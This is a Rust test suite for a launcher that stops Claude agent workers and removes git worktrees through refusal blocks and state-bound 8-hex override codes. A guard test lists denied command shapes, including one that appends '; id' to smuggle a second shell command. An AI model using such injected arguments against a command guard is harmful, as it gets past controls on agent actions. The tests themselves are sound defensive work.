        (strs(&["worktree", "remove", b, "--override", &code]), "worktree add|remove <branch>".into()),
        (strs(&["worktree", "add", "wu/E-X/w9", "--override", &code, "dirty-not-needed"]), "worktree add|remove <branch>".into()),
    ] {
        let (ok, out) = run(&bad);
        assert!(!ok && out.contains(&why), "{bad:?}: {out}");
        assert!(p.join(".git").exists(), "{bad:?} removed the worktree");
    }
    let (_, out) = run(&with(&["session-no-router"]));
    assert_eq!(refusal_block(&out)["code"].as_str(), Some(code.as_str()), "a refused override's fresh block changed the code");

    // a stale code: a file or a commit added after the refusal
    std::fs::write(p.join("later.txt"), "x\n").unwrap();
    let (ok, out) = run(&args);
    assert!(!ok && out.contains(&format!("override refused, its code {code} is stale")) && p.join(".git").exists(), "{out}");
    let y = refusal_block(&out);
    assert_ne!(y["code"].as_str(), Some(code.as_str()));
    std::fs::remove_file(p.join("later.txt")).unwrap();
    git(&p, &["commit", "-q", "--allow-empty", "-m", "more"]);
    let (ok, out) = run(&args);
    assert!(!ok && out.contains("is stale") && p.join(".git").exists(), "{out}");
    let (_, out) = l.run(&["worktree", "remove", b]);
    let (_, _, args) = refusal_parts(&refusal_block(&out));
    let code = args[4].clone();

    // the printed line acts: --force takes the untracked file, the branch stays
    let (ok, out) = run(&args);
    assert_eq!((ok, out.as_str()), (true, format!("REMOVED path={} branch={b} override={code} kinds=session,dirty,unmerged\n", p.display()).as_str()));
    assert!(!p.exists());
    git(&l.main, &["rev-parse", "--verify", "-q", b]);
}

/// E-WTCLEAN epic review round 1: a dirty override's code binds the op, the target, the resolved path and
/// the full dirty state (every path and its content, not the 20-line display), so --force never takes
/// work the router did not see.
#[test]
fn a_dirty_override_code_binds_its_worktree_and_every_files_content() {
    let l = launcher();
    let strs = |v: &[&str]| v.iter().map(|x| x.to_string()).collect::<Vec<_>>();
    let run = |a: &[String]| l.run(&a.iter().map(String::as_str).collect::<Vec<_>>());
    let add = |b: &str| {
        let (ok, out) = l.run(&["worktree", "add", b]);
        assert!(ok, "{out}");
        PathBuf::from(field(&out, "path="))
    };
    let refuse = |b: &str| {
        let (ok, out) = l.run(&["worktree", "remove", b]);
        assert!(!ok, "{out}");
        let y = refusal_block(&out);
        assert_eq!(refusal_parts(&y).0, strs(&["dirty"]), "{out}");
        y["code"].as_str().unwrap().to_string()
    };
    let ov = |b: &str, code: &str| strs(&["worktree", "remove", b, "--override", code, "dirty-not-needed"]);

    // (a) a code read on worktree A never passes worktree B with the same porcelain lines
    let (a, b) = ("wu/E-X/w1-a", "wu/E-X/w1-b");
    let (pa, pb) = (add(a), add(b));
    std::fs::write(pa.join("scratch.txt"), "x\n").unwrap();
    std::fs::write(pb.join("scratch.txt"), "x\n").unwrap();
    let code_a = refuse(a);
    let (ok, out) = run(&ov(b, &code_a));
    assert!(!ok && out.contains("is stale") && pb.join(".git").exists(), "A's code removed B: {out}");

    // (b) a content change to a listed file makes the code stale
    std::fs::write(pa.join("scratch.txt"), "work the router never saw\n").unwrap();
    let (ok, out) = run(&ov(a, &code_a));
    assert!(!ok && out.contains("is stale") && pa.join(".git").exists(), "a changed file's content kept the code: {out}");

    // (c) a change past the 20th file, at the same count, makes the code stale
    for i in 0..25 {
        std::fs::write(pb.join(format!("f{i:02}.txt")), "x\n").unwrap();
    }
    let code_b = refuse(b);
    std::fs::rename(pb.join("f24.txt"), pb.join("f99.txt")).unwrap();
    let (ok, out) = run(&ov(b, &code_b));
    assert!(!ok && out.contains("is stale") && pb.join(".git").exists(), "a change past the 20th file kept the code: {out}");

    // the fresh code still acts
    let code_b = refuse(b);
    let (ok, out) = run(&ov(b, &code_b));
    assert!(ok && !pb.exists(), "{out}");
}
/// E-WTCLEAN epic review round 2: a dirty worktree holding an untracked nested repository, or an
/// untracked file git cannot hash, refuses with no override: its content cannot be bound to a code.
#[test]
fn a_dirty_worktree_whose_content_cannot_be_bound_refuses_with_no_override() {
    let l = launcher();
    let b = "wu/E-X/w1-a";
    let (ok, out) = l.run(&["worktree", "add", b]);
    assert!(ok, "{out}");
    let p = PathBuf::from(field(&out, "path="));
    let code_of = |out: &str| out.contains("\n---\n").then(|| refusal_block(out)["code"].as_str().unwrap().to_string());

    // (1) a nested repository: a file in it changes after the refusal; no code may pass
    let sub = p.join("sub");
    std::fs::create_dir(&sub).unwrap();
    git(&sub, &["init", "-q"]);
    std::fs::write(sub.join("work.txt"), "a\n").unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b]);
    assert!(!ok && out.contains("nested repository") && code_of(&out).is_none(), "{out}");
    std::fs::write(sub.join("work.txt"), "work the router never saw\n").unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b, "--override", "0123abcd", "dirty-not-needed"]);
    assert!(!ok && sub.join("work.txt").exists(), "{out}");
    std::fs::remove_dir_all(&sub).unwrap();

    // (3) a tracked diff git cannot read refuses; a large tracked change still binds by its content
    std::fs::write(p.join("big.txt"), "a".repeat(4 << 20)).unwrap();
    git(&p, &["add", "big.txt"]);
    git(&p, &["commit", "-q", "-m", "big"]);
    let mut big = "a".repeat(4 << 20);
    big.push('b');
    std::fs::write(p.join("big.txt"), &big).unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b]);
    let code = code_of(&out).expect(&out);
    assert!(!ok);
    big.push('c');
    std::fs::write(p.join("big.txt"), &big).unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b, "--override", &code, "dirty-not-needed", "unmerged-landed", "unmerged-unowned"]);
    assert!(!ok && out.contains("is stale") && p.join(".git").exists(), "{out}");
    let blob = String::from_utf8(git(&p, &["rev-parse", "HEAD:big.txt"]).stdout).unwrap();
    let common = String::from_utf8(git(&p, &["rev-parse", "--path-format=absolute", "--git-common-dir"]).stdout).unwrap();
    let obj = PathBuf::from(common.trim()).join("objects").join(&blob[..2]).join(&blob.trim()[2..]);
    std::fs::remove_file(&obj).unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b]);
    assert!(!ok && out.contains("cannot read the diff") && code_of(&out).is_none() && p.join(".git").exists(), "{out}");
    git(&p, &["reset", "-q", "--hard", "HEAD~1"]);

    // (2) an untracked file git cannot hash: the failure refuses, it is never hashed as empty
    let f = p.join("locked.txt");
    std::fs::write(&f, "x\n").unwrap();
    std::fs::set_permissions(&f, std::os::unix::fs::PermissionsExt::from_mode(0o000)).unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b]);
    std::fs::set_permissions(&f, std::os::unix::fs::PermissionsExt::from_mode(0o644)).unwrap();
    assert!(!ok && out.contains("cannot read the untracked files") && code_of(&out).is_none() && p.join(".git").exists(), "{out}");
}

/// E-WTCLEAN: an override never passes the main checkout, the router's checkout or an unreadable
/// session list (the unlinked worktree: a_worktree_whose_git_link_was_changed_is_never_run_git_in);
/// an override on a refusal-free worktree acts as a plain call.
#[test]
fn an_override_never_passes_the_closed_checks() {
    let l = launcher();
    let ov = ["--override", "0123abcd", "dirty-not-needed"];
    let b = "wu/E-X/w1-a";
    let (ok, out) = l.run(&["worktree", "add", b]);
    assert!(ok, "{out}");
    let p = PathBuf::from(field(&out, "path="));
    std::fs::write(l.state.join("agents-ok"), "0").unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b, ov[0], ov[1], ov[2]]);
    assert!(!ok && out.contains("cannot list sessions (claude agents --json)") && p.exists(), "{out}");
    std::fs::remove_file(l.state.join("agents-ok")).unwrap();
    git(&l.main, &["switch", "-q", "-c", "epic/E-M"]);
    git(&l.wt2, &["switch", "-q", "-c", "epic/E-R"]);
    std::fs::write(l.wt2.join("scratch.txt"), "x").unwrap();
    for (branch, why) in [("epic/E-R", "may not remove the router's own checkout"), ("epic/E-M", "may not remove the repository's main checkout")] {
        let o = l.cmd(&["worktree", "remove", branch, ov[0], ov[1], ov[2]], &[]).current_dir(&l.wt2).output().unwrap();
        assert!(!o.status.success() && String::from_utf8_lossy(&o.stderr).contains(why), "{branch}: {o:?}");
    }
    assert!(l.wt2.join("scratch.txt").exists() && l.main.join(".git").exists());
    // nothing refused: the override is not needed and the line names none
    let (ok, out) = l.run(&["worktree", "remove", b, ov[0], ov[1], ov[2]]);
    assert_eq!((ok, out.as_str()), (true, format!("REMOVED path={} branch={b}\n", p.display()).as_str()));
}

/// E-WTCLEAN: a worker still busy after the wait refuses stop with a busy block; its override stops and
/// removes it at once (no second wait), naming the override; a stale code is refused.
#[test]
fn stop_of_a_busy_worker_prints_a_yaml_checklist_and_its_override_stops_it() {
    let l = launcher();
    assert!(l.run(&["spawn", "b", l.wt2.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    edit_row(&l, "b", |r| r["status"] = "busy".into());
    let id = l.sessions().iter().find(|r| r["name"] == "b").unwrap()["id"].as_str().unwrap().to_string();
    let path = l.fast_path();
    let (ok, out) = l.run_env(&["stop", "b"], &[("PATH", &path)]);
    assert!(!ok && out.starts_with("router-worker: stop b refused: worker b is still busy (quiet ?m)"), "{out}");
    let y = refusal_block(&out);
    let (kinds, ids, args) = refusal_parts(&y);
    assert_eq!((kinds, ids), (vec!["busy".to_string()], vec!["busy-reported".to_string(), "busy-stuck".to_string()]));
    let f = &y["refused"][0]["facts"];
    assert_eq!((f["name"].as_str(), f["id"].as_str(), f["branch"].as_str(), f["uncommitted"].as_i64()), (Some("b"), Some(id.as_str()), Some("w2"), Some(0)));
    assert_eq!(f["transcript-changed"].as_str(), Some("none"));
    assert!(calls(&l.state).iter().all(|(_, c)| c[0] != "stop"), "a refused stop called claude stop");

    // the worktree's uncommitted count changed: stale
    std::fs::write(l.wt2.join("scratch.txt"), "x").unwrap();
    let a: Vec<&str> = args.iter().map(String::as_str).collect();
    let (ok, out) = l.run_env(&a, &[("PATH", &path)]);
    assert!(!ok && out.contains("is stale") && refusal_block(&out)["refused"][0]["facts"]["uncommitted"].as_i64() == Some(1), "{out}");
    let (_, _, args) = refusal_parts(&refusal_block(&out));
    let code = args[3].clone();
    let n0 = calls(&l.state).len();
    let a: Vec<&str> = args.iter().map(String::as_str).collect();
    let (ok, out) = l.run_env(&a, &[("PATH", &path)]);
    assert!(
        ok && out.starts_with(&format!("STOPPED name=b id={id} ")) && out.trim_end().ends_with(&format!(" state=busy override={code} kinds=busy")),
        "{out}"
    );
    let new: Vec<Vec<String>> = calls(&l.state)[n0..].iter().map(|(_, c)| c.clone()).collect();
    assert_eq!(new.iter().filter(|c| c[0] == "agents").count(), 1, "the override waited on the busy turn again");
    assert_eq!(new.iter().filter(|c| c[0] != "agents").cloned().collect::<Vec<_>>(), [vec!["stop".to_string(), id.clone()], vec!["rm".to_string(), id]]);
}

/// E-WTCLEAN (UC-ROUTE-6 amended): the guard admits stop <name> and worktree remove <branch> with
/// --override, an 8-hex code and one to six known check ids, and nothing near them; its id list is
/// the launcher's.
#[test]
fn router_guard_admits_exactly_the_two_override_shapes() {
    let sh = std::fs::read_to_string(root().join("scripts/router-worker.sh")).unwrap();
    let line = sh.lines().find(|l| l.starts_with("ov_ids_all=")).unwrap();
    let ids: Vec<&str> = line.trim_start_matches("ov_ids_all=\"").trim_end_matches('"').split(' ').collect();
    let jq = std::fs::read_to_string(root().join("scripts/router-guard.jq")).unwrap();
    assert!(jq.contains(&format!("( ({}))", ids.join("|"))), "the guard's id list is not the launcher's {ids:?}");
    for ok in [
        "scripts/router-worker.sh stop w1".to_string(),
        "scripts/router-worker.sh stop w1 --override 3f9a1c07 busy-reported busy-stuck".into(),
        "scripts/router-worker.sh worktree remove epic/E-X --override 3f9a1c07 dirty-not-needed".into(),
        format!("scripts/router-worker.sh worktree remove wu/E-X/w1-a --override 0123abcd {}", ids[..6].join(" ")),
    ] {
        assert_eq!(bash(&ok), None, "guard denied {ok:?}");
    }
    for no in [
        "scripts/router-worker.sh stop w1 --override",
        "scripts/router-worker.sh stop w1 --override 3f9a1c07",
        "scripts/router-worker.sh stop w1 --override 3f9a1c0 busy-stuck",
        "scripts/router-worker.sh stop w1 --override 3f9a1c07a busy-stuck",
        "scripts/router-worker.sh stop w1 --override 3F9A1C07 busy-stuck",
        "scripts/router-worker.sh stop w1 --override 3f9a1c07 busy-nope",
        "scripts/router-worker.sh stop w1 --override 3f9a1c07 busy-stuck \"x\"",
        "scripts/router-worker.sh stop w1 --override 3f9a1c07 busy-stuck; id",
        "scripts/router-worker.sh stop w1 --override 3f9a1c07 busy-stuck busy-stuck busy-stuck busy-stuck busy-stuck busy-stuck busy-stuck",
        "scripts/router-worker.sh stop w1 --force",
        "scripts/router-worker.sh stop W1",
        "scripts/router-worker.sh worktree remove epic/E-X --override 3f9a1c07",
        "scripts/router-worker.sh worktree remove epic/E-X --override  3f9a1c07 dirty-not-needed",
        "scripts/router-worker.sh worktree remove epic/E-X --override 3f9a1c07 dirty-not-needed --force",
        "scripts/router-worker.sh worktree add epic/E-X --override 3f9a1c07 dirty-not-needed",
        "scripts/router-worker.sh worktree remove epic/E-X --override=3f9a1c07 dirty-not-needed",
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
    assert!(bash("scripts/router-worker.sh stop w1 --override").unwrap().contains("stop <name> [--override <8-hex code> <check-id>...]"));
}

/// E-WTCLEAN e2e (the plan's flow), one scratch repository, the stub CLI, no network: an epic
/// worktree is merged and its worker stopped on the watchdog's word; its archive goes with it. A
/// second worker stays busy over a scratch file: both refusals are passed by the overrides they print;
/// the same override against the main checkout is refused.
#[test]
fn e2e_the_router_retires_a_merged_worktree_and_a_stuck_worker_by_checked_overrides() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let path = l.fast_path();
    let run = |a: &[&str]| l.run_env(a, &[("PATH", &path), ("HOME", h.to_str().unwrap())]);
    let (ok, out) = run(&["worktree", "add", "epic/E-X"]);
    assert!(ok, "{out}");
    let e = PathBuf::from(field(&out, "path="));
    let (ok, out) = run(&["spawn", "e-x", e.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    std::fs::write(e.join("work.txt"), "x\n").unwrap();
    git(&e, &["add", "work.txt"]);
    git(&e, &["commit", "-qm", "epic work"]);
    std::fs::write(l.main.join(".git/info/exclude"), "docs/.archive/\n").unwrap();
    std::fs::create_dir_all(e.join("docs/.archive")).unwrap();
    std::fs::write(e.join("docs/.archive/2026-11-29-e-x-result.html"), "<p>done</p>\n").unwrap();
    git(&l.main, &["merge", "-q", "--no-ff", "-m", "merge epic", "epic/E-X"]);
    let out = facts(&l, h);
    assert!(out.contains("epic/E-X: merged into main, worker e-x still runs - stop e-x"), "{out}");
    let (ok, out) = run(&["stop", "e-x"]);
    assert!(ok && out.starts_with("STOPPED name=e-x "), "{out}");
    assert!(facts(&l, h).contains("epic/E-X: merged into main, no worker - worktree remove epic/E-X"));
    let (ok, out) = run(&["worktree", "remove", "epic/E-X"]);
    assert_eq!((ok, out.as_str()), (true, format!("REMOVED path={} branch=epic/E-X\n", e.display()).as_str()));
    assert!(!e.exists(), "the worktree or its archive is still there");
    git(&l.main, &["rev-parse", "--verify", "-q", "epic/E-X"]);
    assert!(!facts(&l, h).contains("epic/E-X:"), "the Close line is still there");

    // the stuck worker, merged, over an untracked scratch file
    let (ok, out) = run(&["worktree", "add", "epic/E-Y"]);
    assert!(ok, "{out}");
    let y = PathBuf::from(field(&out, "path="));
    assert!(run(&["spawn", "e-y", y.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    git(&l.main, &["merge", "-q", "--no-ff", "-m", "merge epic y", "epic/E-Y"]);
    edit_row(&l, "e-y", |r| r["status"] = "busy".into());
    std::fs::write(y.join("scratch.txt"), "x\n").unwrap();
    let (ok, out) = run(&["stop", "e-y"]);
    assert!(!ok, "{out}");
    let (kinds, _, args) = refusal_parts(&refusal_block(&out));
    assert_eq!(kinds, ["busy"]);
    let (ok, out) = run(&args.iter().map(String::as_str).collect::<Vec<_>>());
    assert!(ok && out.contains(" override=") && out.trim_end().ends_with("kinds=busy"), "{out}");
    let (ok, out) = run(&["worktree", "remove", "epic/E-Y"]);
    assert!(!ok, "{out}");
    let (kinds, _, args) = refusal_parts(&refusal_block(&out));
    assert_eq!(kinds, ["dirty"]);
    // the same override against the main checkout is refused
    git(&l.main, &["switch", "-q", "-c", "epic/E-M"]);
    let mut on_main = args.clone();
    on_main[2] = "epic/E-M".into();
    let (ok, out) = run(&on_main.iter().map(String::as_str).collect::<Vec<_>>());
    assert!(!ok && out.contains("may not remove the router's own checkout") && l.main.join(".git").exists(), "{out}");
    git(&l.main, &["switch", "-q", "main"]);
    let (ok, out) = run(&args.iter().map(String::as_str).collect::<Vec<_>>());
    assert!(ok && out.trim_end().ends_with("kinds=dirty") && !y.exists(), "{out}");
    git(&l.main, &["rev-parse", "--verify", "-q", "epic/E-Y"]);
}
